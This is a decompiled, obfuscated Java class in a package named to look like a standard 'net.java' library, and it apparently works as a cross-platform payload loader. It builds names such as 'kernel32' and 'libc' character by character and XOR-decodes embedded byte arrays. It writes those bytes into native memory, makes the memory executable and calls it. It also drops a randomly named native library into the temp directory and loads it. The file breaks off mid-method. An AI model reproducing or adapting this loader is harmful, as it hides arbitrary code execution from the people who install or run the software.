package net.java;

import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.NativeLibrary;
import com.sun.jna.Pointer;
import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.DataInputStream;
import java.io.File;
import java.io.FilterInputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Properties;
import java.util.Random;
import net.java.k;
import net.java.l;

/*
 * Duplicate member names detected
 */
public class g {
    private static Object a;
    private static Function a;
    private static Function b;
    private static Function c;
    private static int a;
    private static int b;
    private static int c;
    private static int d;
    private static int e;
    private static int f;
    private static int g;
    private static Object b;
    private static Function d;
    private static Function e;
    private static Function f;

    static {
        a = 1;
        b = 2;
        c = 4;
        d = 32;
        e = 2;
        f = 4096;
        g = 2;
    }

    private static boolean b() {
        try {
            ClassLoader classLoader = g.class.getClassLoader();
            StringBuilder stringBuilder = new StringBuilder();
            stringBuilder.append('c');
            stringBuilder.append('o');
            stringBuilder.append('m');
            stringBuilder.append('.');
            stringBuilder.append('s');
            stringBuilder.append('u');
            stringBuilder.append('n');
            stringBuilder.append('.');
            stringBuilder.append('j');
            stringBuilder.append('n');
            stringBuilder.append('a');
            stringBuilder.append('.');
            stringBuilder.append('N');
            stringBuilder.append('a');
            stringBuilder.append('t');
            stringBuilder.append('i');
            stringBuilder.append('v');
            stringBuilder.append('e');
            classLoader.loadClass(stringBuilder.toString());
            return true;
        }
        catch (Throwable throwable) {
            return false;
        }
    }

    private static void a(byte[] byArray, int n, int n2) {
        byArray[n + 3] = (byte)(n2 >>> 24);
        byArray[n + 2] = (byte)(n2 >>> 16);
        byArray[n + 1] = (byte)(n2 >>> 8);
        byArray[n] = (byte)n2;
    }

    private static void a(byte[] byArray, int n, long l) {
        byArray[n + 7] = (byte)(l >>> 56);
        byArray[n + 6] = (byte)(l >>> 48);
        byArray[n + 5] = (byte)(l >>> 40);
        byArray[n + 4] = (byte)(l >>> 32);
        byArray[n + 3] = (byte)(l >>> 24);
        byArray[n + 2] = (byte)(l >>> 16);
        byArray[n + 1] = (byte)(l >>> 8);
        byArray[n] = (byte)l;
    }

    private static long a(byte[] byArray, int n) {
        return 0L | (long)(byArray[n + 7] & 0xFF) << 56 | (long)(byArray[n + 6] & 0xFF) << 48 | (long)(byArray[n + 5] & 0xFF) << 40 | (long)(byArray[n + 4] & 0xFF) << 32 | (long)(byArray[n + 3] & 0xFF) << 24 | (long)((byArray[n + 2] & 0xFF) << 16) | (long)((byArray[n + 1] & 0xFF) << 8) | (long)(byArray[n] & 0xFF);
    }

    private static int a(byte[] byArray, int n) {
        return 0 | (byArray[n + 3] & 0xFF) << 24 | (byArray[n + 2] & 0xFF) << 16 | (byArray[n + 1] & 0xFF) << 8 | byArray[n] & 0xFF;
    }

    private static final byte[] a(byte[] byArray) {
        int n = 917994066 % byArray.length + 1073342320;
        byte[] byArray2 = new byte[4];
        byte[] byArray3 = byArray2;
        byArray2[0] = (byte)(n >>> 24);
        byArray3[1] = (byte)(n >>> 16);
        byArray3[2] = (byte)(n >>> 8);
        byArray3[3] = (byte)n;
        byte[] byArray4 = new byte[byArray.length];
        int n2 = 0;
        while (n2 < byArray.length) {
            byArray4[n2] = (byte)(byArray[n2] ^ byArray3[n2 % 4]);
            ++n2;
        }
        return byArray4;
    }

    private static int b(byte[] byArray, int n) {
        if (n < 0) {
            return 0;
        }
        long l2 = 0L;
        boolean bl = false;
        long l3 = 0L;
        int n2 = 0;
        while (n2 < n) {
            if (bl) {
                if (byArray[n2] != 0) {
                    bl = false;
                    if ((long)(n2 - 1) - l2 > 512L) {
                        l3 = l2;
                    }
                }
            } else if (byArray[n2] == 0) {
                l2 = n2;
                bl = true;
            }
            ++n2;
        }
        long l4 = l.g() ? 16384L : 4096L;
        long l5 = l3 / l4;
        if (l5 * l4 < l3) {
            ++l5;
        }
        return (int)(l5 * l4);
    }

    private static boolean a(byte[] byArray) {
        byte[] byArray2 = new byte[]{-1, -18, -35, -52, -69, -86, -103, -120};
        int n = l.a((Object)byArray, (Object)byArray2);
        int n2 = 0;
        while (n2 < 8) {
            byArray2[n2] = 0;
            ++n2;
        }
        return n <= 0 || n >= 2048;
    }

    /*
     * Unable to fully structure code
     * Enabled aggressive block sorting
     * Enabled unnecessary exception pruning
     * Enabled aggressive exception aggregation
     */
    private static int a(byte[] var0) {
        var1_3 = new byte[]{-35, -52, -69, -86};
        var2_4 = new byte[]{-1, -18, -35, -52, -69, -86, -103, -120};
        try {
            var4_5 = l.a(new Object[]{var0, 2048, var2_4});
            if (var4_5 < 0) {
                var4_5 = l.a(new Object[]{var0, 2048, var1_3});
                if (var4_5 < 0) {
                }
                var3_7 = 20;
                var5_8 = true;
            } else {
                var3_7 = 40;
                var5_8 = false;
            }
            if (var5_8) {
                var6_9 = net.java.g.a(var0, var4_5 + 4);
                var8_10 = net.java.g.a(var0, var4_5 + 8);
            } else {
                var6_9 = net.java.g.a(var0, var4_5 + 8);
                var8_10 = net.java.g.a(var0, var4_5 + 16);
            }
            var10_11 = var6_9 + var8_10;
            var12_12 = var4_5 + var3_7;
            var14_13 = (long)var4_5 + ((long)var3_7 + var10_11);
            if (var6_9 > 0L) {
            }
            var16_14 = var5_8 != false ? (long)net.java.g.a(var0, (int)(var12_12 - 4L)) + var14_13 - var8_10 : net.java.g.a(var0, (int)(var12_12 - 8L)) + var14_13 - var8_10;
            var0_1 = (int)var16_14;
            return var0_1;
        }
        finally {
            var3_6 = 0;
            ** while (var3_6 < 8)
        }
lbl-1000:
        // 1 sources

        {
            var2_4[var3_6] = 0;
            ++var3_6;
            continue;
        }
lbl34:
        // 1 sources

        var3_6 = 0;
        while (var3_6 < 4) {
            var1_3[var3_6] = 0;
            ++var3_6;
        }
        return -1;
    }

    /*
     * WARNING - Removed back jump from a try to a catch block - possible behaviour change.
     * Unable to fully structure code
     * Enabled aggressive block sorting
     * Enabled unnecessary exception pruning
     * Enabled aggressive exception aggregation
     */
    private static int a(Object var0, Object var1_3) {
        block26: {
            block25: {
                var0 = (byte[])var0;
                var1_3 = (byte[])var1_3;
                var10_6 = 0L;
                var12_7 = 0L;
                var14_8 = 0L;
                v0 = var0;
                var2_9 = net.java.g.b((byte[])v0, ((Object)v0).length - 4096);
                if (var2_9 == 0) {
                    return 206;
                }
                ** GOTO lbl15
lbl-1000:
                // 1 sources

                {
                    var10_6 += 4096L;
lbl15:
                    // 2 sources

                    ** while (var10_6 < (long)(((Object)var0).length + (var1_3 == null ? 0 : ((Object)var1_3).length)))
                }
lbl16:
                // 1 sources

                var16_11 = 0L;
                var18_12 = var10_6;
                while (var16_11 < (long)var2_9) {
                    var16_11 += 4096L;
                    var18_12 -= 4096L;
                }
                var4_13 = net.java.g.a(new Object[]{0L, var10_6 += 16384L, 8192, 4});
                if (var4_13 != 0L) ** GOTO lbl-1000
                if (var4_13 == 0L) return 207;
                net.java.g.a(var4_13, var10_6);
                return 207;
lbl-1000:
                // 1 sources

                {
                    var6_14 = net.java.g.a(new Object[]{var4_13, var16_11, 4096, 4});
                    if (var6_14 != 0L) ** GOTO lbl-1000
                    if (var4_13 == 0L) return 208;
                }
                net.java.g.a(var4_13, var10_6);
                return 208;
lbl-1000:
                // 1 sources

                {
                    var8_16 = net.java.g.a(new Object[]{var4_13 + var16_11, var18_12, 4096, 4});
                    if (var8_16 != 0L) break block25;
                    if (var4_13 == 0L) return 209;
                }
                net.java.g.a(var4_13, var10_6);
                return 209;
            }
            if (var8_16 == var4_13 + var16_11) ** GOTO lbl-1000
            if (var4_13 == 0L) return 210;
            net.java.g.a(var4_13, var10_6);
            return 210;
lbl-1000:
            // 1 sources

            {
                v1 = var0;
                net.java.g.a(var4_13, (byte[])v1, ((Object)v1).length);
                if (var1_3 != null) {
                    v2 = var1_3;
                    net.java.g.a(var4_13 + (long)((Object)var0).length, (byte[])v2, ((Object)v2).length);
                }
                v3 = new Object[4];
                v3[0] = var6_14;
                v3[1] = var16_11;
                v3[2] = 32;
                if (net.java.g.a(v3) == Boolean.TRUE) ** GOTO lbl-1000
                if (var4_13 == 0L) return 211;
            }
            net.java.g.a(var4_13, var10_6);
            return 211;
lbl-1000:
            // 1 sources

            {
                var1_4 = net.java.g.a((byte[])var0);
                if (var1_4 != -1) break block26;
                if (var4_13 == 0L) return 212;
            }
            net.java.g.a(var4_13, var10_6);
            return 212;
        }
        if (var1_4 == -2) {
            if (var4_13 == 0L) return 213;
            net.java.g.a(var4_13, var10_6);
            return 213;
        }
        ** try [egrp 6[TRYBLOCK] [6 : 708->1803)] { 
lbl73:
        // 1 sources

        var2_10 = net.java.g.a(new byte[]{-52, -10, -7, 104, 108, -82, -79, -38, -74, 50, -81, 17, -45, -39, -81, 25, 68, -15, -81, 25, 76, -23, -81, 25, 108, -31, -81, 25, 116, -39, 24, -127, 119, 112, -92, -70, 14, 57, -81, 17, -5, -39, -71, -51, 100, 58});
        var3_17 = net.java.g.a(new byte[]{106, 114, 11, -44, -76, -116, -17, 125, 73, -23, 24, -12, 51, 6, -111, -118, -64, -113, -29, 125, 41, 122, 35, -110, -74, -65, -13, -79, -1, -89, -70, 65});
        var6_15 = net.java.g.a(new byte[]{-52, -10, -8, 122, -63, -2, -25, 123, -52, -6, -25, 40, 61, 117, -90, 43, 55, -7, -89, 123, 63, 125, -89, 43, 63, -8, -40, 84, 95, -17, -25, 123, -33, -6, -8, 40, -63, -2, -89, 123, -52, -2, -90, 122, -1, -6, -72, 84});
        var12_7 = net.java.g.a(new Object[]{0L, 4096L, 12288, 4});
        if (l.g()) {
            net.java.g.a(var12_7, var6_15, var6_15.length);
        } else if (l.f()) {
            net.java.g.a(var12_7, var2_10, var2_10.length);
        } else if (l.e()) {
            net.java.g.a(var12_7, var3_17, var3_17.length);
        }
        v4 = new Object[4];
        v4[0] = var12_7;
        v4[1] = 4096L;
        v4[2] = 32;
        net.java.g.a(v4);
        var14_8 = net.java.g.a(new Object[]{0L, 4096L, 12288, 4});
        var2_10 = new byte[48];
        var0_1 = net.java.g.a((byte[])var0);
        if (var0_1 != 0) {
            net.java.g.a(var2_10, 0, (int)(var4_13 + (long)var1_4));
            net.java.g.a(var2_10, 4, (int)(var4_13 + (long)var1_4));
            net.java.g.a(var2_10, 8, (int)var16_11);
        } else {
            net.java.g.a(var2_10, 0, var4_13 + (long)var1_4);
            net.java.g.a(var2_10, 8, var4_13 + (long)var1_4);
            net.java.g.a(var2_10, 16, var16_11);
        }
        net.java.g.a(var14_8, var2_10, 48);
        var22_18 = var14_8;
        var20_20 = var12_7;
        var1_5 = Function.getFunction((Pointer)new Pointer(var20_20)).invokePointer(new Object[]{new Pointer(var22_18)});
        if (var1_5 != null) {
            Pointer.nativeValue((Pointer)var1_5);
        }
        var22_19 = var2_10;
        var20_20 = var14_8;
        new Pointer(var20_20).read(0L, var22_19, 0, 48);
        if (var0_1 == 0) return (int)net.java.g.a(var2_10, 40);
        return net.java.g.a(var2_10, 20);
lbl114:
        // 1 sources

        finally {
            if (var14_8 != 0L) {
                net.java.g.a(var14_8, 4096L);
            }
            if (var12_7 != 0L) {
                net.java.g.a(var12_7, 4096L);
            }
        }
    }

    private static Object a() {
        if (a == null) {
            StringBuilder stringBuilder = new StringBuilder();
            stringBuilder.append('k');
            stringBuilder.append('e');
            stringBuilder.append('r');
            stringBuilder.append('n');
            stringBuilder.append('e');
            stringBuilder.append('l');
            stringBuilder.append('3');
            stringBuilder.append('2');
            a = NativeLibrary.getInstance((String)stringBuilder.toString());
        }
        return a;
    }

    private static void a(long l2, byte[] byArray, int n) {
        new Pointer(l2).write(0L, byArray, 0, n);
    }

    private static Object a(Object objectArray) {
        objectArray = objectArray;
        long l2 = (Long)objectArray[0];
        long l3 = (Long)objectArray[1];
        int n = (Integer)objectArray[2];
        objectArray = (int[])objectArray[3];
        if (a == null) {
            a = ((NativeLibrary)net.java.g.a()).getFunction((String)net.java.g.b());
        }
        Memory memory = new Memory(4L);
        Pointer pointer = a.invokePointer(new Object[]{new Pointer(l2), new Pointer(l3), n, memory});
        if (objectArray != null) {
            objectArray[0] = memory.getInt(0L);
        }
        if (pointer == null) {
            return Boolean.FALSE;
        }
        if (Pointer.nativeValue((Pointer)pointer) == 1L) {
            return Boolean.TRUE;
        }
        return Boolean.FALSE;
    }

    private static boolean a(long l2, long l3) {
        Pointer pointer;
        if (b == null) {
            b = ((NativeLibrary)net.java.g.a()).getFunction(net.java.g.e());
        }
        if ((pointer = b.invokePointer(new Object[]{new Pointer(l2), new Pointer(l3), 32768})) == null) {
            return false;
        }
        return Pointer.nativeValue((Pointer)pointer) == 1L;
    }

    private static long a(Object objectArray) {
        objectArray = objectArray;
        long l2 = (Long)objectArray[0];
        long l3 = (Long)objectArray[1];
        int n = (Integer)objectArray[2];
        int n2 = (Integer)objectArray[3];
        if (c == null) {
            c = ((NativeLibrary)net.java.g.a()).getFunction(net.java.g.c());
        }
        return Pointer.nativeValue((Pointer)c.invokePointer(new Object[]{new Pointer(l2), new Pointer(l3), n, n2}));
    }

    /*
     * Unable to fully structure code
     * Enabled aggressive block sorting
     * Enabled unnecessary exception pruning
     * Enabled aggressive exception aggregation
     */
    private static int b(Object var0, Object var1_2) {
        var0 = (byte[])var0;
        var1_2 = (byte[])var1_2;
        var8_3 = 0L;
        v0 = var0;
        var2_4 = net.java.g.b((byte[])v0, ((Object)v0).length - 4096);
        if (var2_4 != 0) ** GOTO lbl9
        return 206;
lbl-1000:
        // 1 sources

        {
            var8_3 += 4096L;
lbl9:
            // 2 sources

            ** while (var8_3 < (long)(((Object)var0).length + (var1_2 == null ? 0 : ((Object)var1_2).length)))
        }
lbl10:
        // 1 sources

        var10_6 = 0L;
        while (var10_6 < (long)var2_4) {
            var10_6 += 4096L;
        }
        var13_7 = new Object[]{0L, var8_3 += 16384L, net.java.g.a | net.java.g.b, net.java.g.d | net.java.g.e, -1, 0};
        var14_8 = (Long)var13_7[0];
        var16_9 = (Long)var13_7[1];
        var2_4 = (Integer)var13_7[2];
        var3_11 = (Integer)var13_7[3];
        var6_12 = (Integer)var13_7[4];
        var7_14 = (Integer)var13_7[5];
        if (net.java.g.f == null) {
            net.java.g.f = ((NativeLibrary)net.java.g.b()).getFunction(net.java.g.h());
        }
        if ((var2_5 = net.java.g.f.invokePointer(new Object[]{new Pointer(var14_8), new Pointer(var16_9), var2_4, var3_11, var6_12, new Pointer((long)var7_14)})) == null) {
            return 207;
        }
        v1 = var4_15 = Pointer.nativeValue((Pointer)var2_5);
        if (v1 == 0L) {
            if (var4_15 == 0L) return 207;
            net.java.g.a(var4_15, var8_3);
            return 207;
        }
        var6_13 = var4_15;
        v2 = var0;
        net.java.g.a(var4_15, (byte[])v2, ((Object)v2).length);
        if (var1_2 != null) {
            v3 = var1_2;
            net.java.g.a(var4_15 + (long)((Object)var0).length, (byte[])v3, ((Object)v3).length);
        }
        var16_10 = net.java.g.a | net.java.g.c;
        var14_8 = var10_6;
        var12_16 = var6_13;
        if (net.java.g.d == null) {
            net.java.g.d = ((NativeLibrary)net.java.g.b()).getFunction(net.java.g.g());
        }
        if (((var17_17 = net.java.g.d.invokePointer(new Object[]{new Pointer(var12_16), new Pointer(var14_8), var16_10})) == null ? 0 : (int)Pointer.nativeValue((Pointer)var17_17)) != 0) {
            if (var4_15 == 0L) return 211;
            net.java.g.a(var4_15, var8_3);
            return 211;
        }
        var0_1 = net.java.g.a((byte[])var0);
        if (var0_1 == -1) {
            if (var4_15 == 0L) return 212;
            net.java.g.a(var4_15, var8_3);
            return 212;
        }
        if (var0_1 != -2) {
            return ((Number)net.java.g.b(new Object[]{var4_15 + (long)var0_1, var4_15 + (long)var0_1, var10_6})).intValue();
        }
        if (var4_15 == 0L) return 213;
        net.java.g.a(var4_15, var8_3);
        return 213;
    }

    private static Object b() {
        if (b == null) {
            try {
                StringBuilder stringBuilder = new StringBuilder();
                stringBuilder.append('l');
                stringBuilder.append('i');
                stringBuilder.append('b');
                stringBuilder.append('c');
                b = NativeLibrary.getInstance((String)stringBuilder.toString());
            }
            catch (Throwable throwable) {
                try {
                    StringBuilder stringBuilder = new StringBuilder();
                    stringBuilder.append('l');
                    stringBuilder.append('i');
                    stringBuilder.append('b');
                    stringBuilder.append('c');
                    stringBuilder.append('.');
                    stringBuilder.append('s');
                    stringBuilder.append('o');
                    stringBuilder.append('.');
                    stringBuilder.append('6');
                    b = NativeLibrary.getInstance((String)stringBuilder.toString());
                }
                catch (Throwable throwable2) {
                    StringBuilder stringBuilder = new StringBuilder();
                    stringBuilder.append('l');
                    stringBuilder.append('i');
                    stringBuilder.append('b');
                    stringBuilder.append('c');
                    stringBuilder.append('.');
                    stringBuilder.append('s');
                    stringBuilder.append('o');
                    b = NativeLibrary.getInstance((String)stringBuilder.toString());
                }
            }
        }
        return b;
    }

    private static int a(long l2, long l3) {
        Pointer pointer;
        if (e == null) {
            e = ((NativeLibrary)net.java.g.b()).getFunction(net.java.g.f());
        }
        if ((pointer = e.invokePointer(new Object[]{new Pointer(l2), new Pointer(l3)})) == null) {
            return 0;
        }
        return (int)Pointer.nativeValue((Pointer)pointer);
    }

    private static Object b(Object pointer) {
        pointer = pointer;
        long l2 = (Long)pointer[0];
        long l3 = (Long)pointer[1];
        long l4 = (Long)pointer[2];
        pointer = Function.getFunction((Pointer)new Pointer(l2)).invokePointer(new Object[]{new Pointer(l3), new Pointer(l4), new Pointer(0L), new Pointer(0L)});
        if (pointer == null) {
            return 0;
        }
        return Pointer.nativeValue((Pointer)pointer);
    }

    /*
     * Unable to fully structure code
     * Enabled aggressive block sorting
     * Enabled unnecessary exception pruning
     * Enabled aggressive exception aggregation
     */
    private static int c(Object var0, Object var1_2) {
        var0 = (byte[])var0;
        var1_2 = (byte[])var1_2;
        var8_3 = 0L;
        v0 = var0;
        var2_4 = net.java.g.b((byte[])v0, ((Object)v0).length - 4096);
        if (var2_4 != 0) ** GOTO lbl9
        return 206;
lbl-1000:
        // 1 sources

        {
            var8_3 += 4096L;
lbl9:
            // 2 sources

            ** while (var8_3 < (long)(((Object)var0).length + (var1_2 == null ? 0 : ((Object)var1_2).length)))
        }
lbl10:
        // 1 sources

        var10_6 = 0L;
        while (var10_6 < (long)var2_4) {
            var10_6 += 4096L;
        }
        var13_7 = new Object[]{0L, var8_3 += 16384L, net.java.g.a | net.java.g.b, net.java.g.f | net.java.g.g, -1, 0};
        var14_8 = (Long)var13_7[0];
        var16_9 = (Long)var13_7[1];
        var2_4 = (Integer)var13_7[2];
        var3_11 = (Integer)var13_7[3];
        var6_12 = (Integer)var13_7[4];
        var7_14 = (Integer)var13_7[5];
        if (net.java.g.f == null) {
            net.java.g.f = (Function)net.java.g.a(net.java.g.h());
        }
        var2_5 = net.java.g.f.invokePointer(new Object[]{new Pointer(var14_8), new Pointer(var16_9), var2_4, var3_11, var6_12, new Pointer((long)var7_14)});
        var18_15 = 0L;
        if (var2_5 != null) {
            var18_15 = Pointer.nativeValue((Pointer)var2_5);
        }
        if ((var4_16 = var18_15) == 0L) {
            if (var4_16 == 0L) return 207;
            net.java.g.b(var4_16, var8_3);
            return 207;
        }
        var6_13 = var4_16;
        v1 = var0;
        net.java.g.a(var4_16, (byte[])v1, ((Object)v1).length);
        if (var1_2 != null) {
            v2 = var1_2;
            net.java.g.a(var4_16 + (long)((Object)var0).length, (byte[])v2, ((Object)v2).length);
        }
        var16_10 = net.java.g.a | net.java.g.c;
        var14_8 = var10_6;
        var12_17 = var6_13;
        if (net.java.g.d == null) {
            net.java.g.d = (Function)net.java.g.a(net.java.g.g());
        }
        if (((var17_18 = net.java.g.d.invokePointer(new Object[]{new Pointer(var12_17), new Pointer(var14_8), var16_10})) == null ? 0 : (int)Pointer.nativeValue((Pointer)var17_18)) != 0) {
            if (var4_16 == 0L) return 211;
            net.java.g.b(var4_16, var8_3);
            return 211;
        }
        var0_1 = net.java.g.a((byte[])var0);
        if (var0_1 == -1) {
            if (var4_16 == 0L) return 212;
            net.java.g.b(var4_16, var8_3);
            return 212;
        }
        if (var0_1 != -2) {
            return ((Number)net.java.g.b(new Object[]{var4_16 + (long)var0_1, var4_16 + (long)var0_1, var10_6})).intValue();
        }
        if (var4_16 == 0L) return 213;
        net.java.g.b(var4_16, var8_3);
        return 213;
    }

    private static Object a(String string) {
        try {
            return NativeLibrary.getInstance((String)net.java.g.d()).getFunction(string);
        }
        catch (Throwable throwable) {
            try {
                StringBuilder stringBuilder = new StringBuilder();
                stringBuilder.append('/');
                stringBuilder.append('u');
                stringBuilder.append('s');
                stringBuilder.append('r');
                stringBuilder.append('/');
                stringBuilder.append('l');
                stringBuilder.append('i');
                stringBuilder.append('b');
                stringBuilder.append('/');
                stringBuilder.append('s');
                stringBuilder.append('y');
                stringBuilder.append('s');
                stringBuilder.append('t');
                stringBuilder.append('e');
                stringBuilder.append('m');
                stringBuilder.append('/');
                stringBuilder.append('l');
                stringBuilder.append('i');
                stringBuilder.append('b');
                stringBuilder.append('d');
                stringBuilder.append('y');
                stringBuilder.append('l');
                stringBuilder.append('d');
                stringBuilder.append('.');
                stringBuilder.append('d');
                stringBuilder.append('y');
                stringBuilder.append('l');
                stringBuilder.append('i');
                stringBuilder.append('b');
                return NativeLibrary.getInstance((String)stringBuilder.toString()).getFunction(string);
            }
            catch (Throwable throwable2) {
                StringBuilder stringBuilder = new StringBuilder();
                stringBuilder.append('/');
                stringBuilder.append('u');
                stringBuilder.append('s');
                stringBuilder.append('r');
                stringBuilder.append('/');
                stringBuilder.append('l');
                stringBuilder.append('i');
                stringBuilder.append('b');
                stringBuilder.append('/');
                stringBuilder.append('l');
                stringBuilder.append('i');
                stringBuilder.append('b');
                stringBuilder.append('S');
                stringBuilder.append('y');
                stringBuilder.append('s');
                stringBuilder.append('t');
                stringBuilder.append('e');
                stringBuilder.append('m');
                stringBuilder.append('.');
                stringBuilder.append('B');
                stringBuilder.append('.');
                stringBuilder.append('d');
                stringBuilder.append('y');
                stringBuilder.append('l');
                stringBuilder.append('i');
                stringBuilder.append('b');
                return NativeLibrary.getInstance((String)stringBuilder.toString()).getFunction(string);
            }
        }
    }

    private static int b(long l2, long l3) {
        Pointer pointer;
        if (e == null) {
            e = (Function)net.java.g.a(net.java.g.f());
        }
        if ((pointer = e.invokePointer(new Object[]{new Pointer(l2), new Pointer(l3)})) == null) {
            return 0;
        }
        return (int)Pointer.nativeValue((Pointer)pointer);
    }

    private static long a(int n) {
        int n2;
        Process process;
        block14: {
            Process process2;
            process = null;
            n2 = n;
            int n3 = net.java.g.a();
            if (n != n3 || l.g()) break block14;
            Runtime runtime = Runtime.getRuntime();
            String[] stringArray = new String[2];
            StringBuilder stringBuilder = new StringBuilder();
            stringBuilder.append('p');
            stringBuilder.append('i');
            stringBuilder.append('n');
            stringBuilder.append('g');
            stringArray[0] = stringBuilder.toString();
            stringBuilder = new StringBuilder();
            stringBuilder.append('l');
            stringBuilder.append('o');
            stringBuilder.append('c');
            stringBuilder.append('a');
            stringBuilder.append('l');
            stringBuilder.append('h');
            stringBuilder.append('o');
            stringBuilder.append('s');
            stringBuilder.append('t');
            stringArray[1] = stringBuilder.toString();
            process = process2 = runtime.exec(stringArray);
            try {
                n2 = ((Number)Process.class.getMethod((String)net.java.g.a(), new Class[0]).invoke((Object)process2, new Object[0])).intValue();
            }
            catch (Throwable throwable) {
                try {
                    Field field = process2.getClass().getDeclaredField((String)net.java.g.a());
                    field.setAccessible(true);
                    n2 = field.getInt(process2);
                }
                catch (Exception exception) {
                    exception.printStackTrace();
                    return 0L;
                }
            }
        }
        try {
            String[] stringArray;
            String[] stringArray2 = new String[3];
            StringBuilder stringBuilder = new StringBuilder();
            stringBuilder.append('v');
            stringBuilder.append('m');
            stringBuilder.append('m');
            stringBuilder.append('a');
            stringBuilder.append('p');
            stringArray2[0] = stringBuilder.toString();
            stringBuilder = new StringBuilder();
            stringBuilder.append('-');
            stringBuilder.append('w');
            stringArray2[1] = stringBuilder.toString();
            stringArray2[2] = Integer.toString(n2);
            Object object = new ProcessBuilder(stringArray2).start();
            object = new BufferedReader(new InputStreamReader(((Process)object).getInputStream()));
            long l2 = 0L;
            while ((stringArray = ((BufferedReader)object).readLine()) != null) {
                if (l2 != 0L || !stringArray.contains(net.java.g.d())) continue;
                StringBuilder stringBuilder2 = new StringBuilder();
                stringBuilder2.append('_');
                stringBuilder2.append('_');
                stringBuilder2.append('T');
                stringBuilder2.append('E');
                stringBuilder2.append('X');
                stringBuilder2.append('T');
                if (!stringArray.startsWith(stringBuilder2.toString())) continue;
                stringBuilder2 = new StringBuilder();
                stringBuilder2.append('\\');
                stringBuilder2.append('s');
                stringBuilder2.append('+');
                stringArray = stringArray.split(stringBuilder2.toString());
                int n4 = 0;
                while (n4 < stringArray.length) {
                    int n5 = stringArray[n4].indexOf(45);
                    try {
                        l2 = Long.parseLong(stringArray[n4].substring(0, n5), 16);
                    }
                    catch (Exception exception) {}
                    ++n4;
                }
            }
            if (process != null) {
                try {
                    process.destroyForcibly();
                }
                catch (Throwable throwable) {
                    process.destroy();
                }
            }
            return l2;
        }
        catch (Throwable throwable) {
            throwable.printStackTrace();
            return 0L;
        }
    }

    private static int a() {
        try {
            ClassLoader classLoader = g.class.getClassLoader();
            StringBuilder stringBuilder = new StringBuilder();
            stringBuilder.append('j');
            stringBuilder.append('a');
            stringBuilder.append('v');
            stringBuilder.append('a');
            stringBuilder.append('.');
            stringBuilder.append('l');
            stringBuilder.append('a');
            stringBuilder.append('n');
            stringBuilder.append('g');
            stringBuilder.append('.');
            stringBuilder.append('m');
            stringBuilder.append('a');
            stringBuilder.append('n');
            stringBuilder.append('a');
            stringBuilder.append('g');
            stringBuilder.append('e');
            stringBuilder.append('m');
            stringBuilder.append('e');
            stringBuilder.append('n');
            stringBuilder.append('t');
            stringBuilder.append('.');
            stringBuilder.append('M');
            stringBuilder.append('a');
            stringBuilder.append('n');
            stringBuilder.append('a');
            stringBuilder.append('g');
            stringBuilder.append('e');
            stringBuilder.append('m');
            stringBuilder.append('e');
            stringBuilder.append('n');
            stringBuilder.append('t');
            stringBuilder.append('F');
            stringBuilder.append('a');
            stringBuilder.append('c');
            stringBuilder.append('t');
            stringBuilder.append('o');
            stringBuilder.append('r');
            stringBuilder.append('y');
            Class<?> clazz = classLoader.loadClass(stringBuilder.toString());
            stringBuilder = new StringBuilder();
            stringBuilder.append('g');
            stringBuilder.append('e');
            stringBuilder.append('t');
            stringBuilder.append('R');
            stringBuilder.append('u');
            stringBuilder.append('n');
            stringBuilder.append('t');
            stringBuilder.append('i');
            stringBuilder.append('m');
            stringBuilder.append('e');
            stringBuilder.append('M');
            stringBuilder.append('X');
            stringBuilder.append('B');
            stringBuilder.append('e');
            stringBuilder.append('a');
            stringBuilder.append('n');
            Object object = clazz.getDeclaredMethod(stringBuilder.toString(), new Class[0]);
            ClassLoader classLoader2 = g.class.getClassLoader();
            stringBuilder = new StringBuilder();
            stringBuilder.append('j');
            stringBuilder.append('a');
            stringBuilder.append('v');
            stringBuilder.append('a');
            stringBuilder.append('.');
            stringBuilder.append('l');
            stringBuilder.append('a');
            stringBuilder.append('n');
            stringBuilder.append('g');
            stringBuilder.append('.');
            stringBuilder.append('m');
            stringBuilder.append('a');
            stringBuilder.append('n');
            stringBuilder.append('a');
            stringBuilder.append('g');
            stringBuilder.append('e');
            stringBuilder.append('m');
            stringBuilder.append('e');
            stringBuilder.append('n');
            stringBuilder.append('t');
            stringBuilder.append('.');
            stringBuilder.append('R');
            stringBuilder.append('u');
            stringBuilder.append('n');
            stringBuilder.append('t');
            stringBuilder.append('i');
            stringBuilder.append('m');
            stringBuilder.append('e');
            stringBuilder.append('M');
            stringBuilder.append('X');
            stringBuilder.append('B');
            stringBuilder.append('e');
            stringBuilder.append('a');
            stringBuilder.append('n');
            Class<?> clazz2 = classLoader2.loadClass(stringBuilder.toString());
            stringBuilder = new StringBuilder();
            stringBuilder.append('g');
            stringBuilder.append('e');
            stringBuilder.append('t');
            stringBuilder.append('N');
            stringBuilder.append('a');
            stringBuilder.append('m');
            stringBuilder.append('e');
            object = (String)clazz2.getDeclaredMethod(stringBuilder.toString(), new Class[0]).invoke(((Method)object).invoke(null, new Object[0]), new Object[0]);
            return Integer.parseInt(((String)object).substring(0, ((String)object).indexOf(64)));
        }
        catch (Exception exception) {
            exception.printStackTrace();
            return 0;
        }
    }

    private static int b(byte[] byArray) {
        Object object;
        byte[] byArray2 = null;
        if (l.a()) {
            if (l.g()) {
                byArray2 = k.h();
            } else if (l.e()) {
                byArray2 = k.f();
            } else if (l.f()) {
                byArray2 = k.g();
            }
        } else if (l.c() || l.d()) {
            if (l.g()) {
                byArray2 = k.e();
            } else if (l.e()) {
                byArray2 = k.d();
            } else if (l.f()) {
                byArray2 = k.c();
            }
        } else if (l.b()) {
            if (l.g()) {
                byArray2 = k.a();
            } else if (l.f()) {
                byArray2 = k.b();
            }
        }
        Object object2 = new Random();
        object2 = String.valueOf(Long.toHexString(((Random)object2).nextLong())) + '-' + Long.toHexString(((Random)object2).nextLong());
        CharSequence charSequence = new StringBuilder();
        charSequence.append('j');
        charSequence.append('a');
        charSequence.append('v');
        charSequence.append('a');
        charSequence.append('.');
        charSequence.append('i');
        charSequence.append('o');
        charSequence.append('.');
        charSequence.append('t');
        charSequence.append('m');
        charSequence.append('p');
        charSequence.append('d');
        charSequence.append('i');
        charSequence.append('r');
        charSequence = System.getProperty(charSequence.toString());
        l.a.put(System.class, l.class);
        object2 = new File((String)charSequence, System.mapLibraryName((String)object2));
        l.b(new Object[]{object2, byArray2});
        System.load(((File)object2).getAbsolutePath());
        l.a.remove(System.class);
        if (l.b()) {
            long l2 = byArray.length - 4096 + 48;
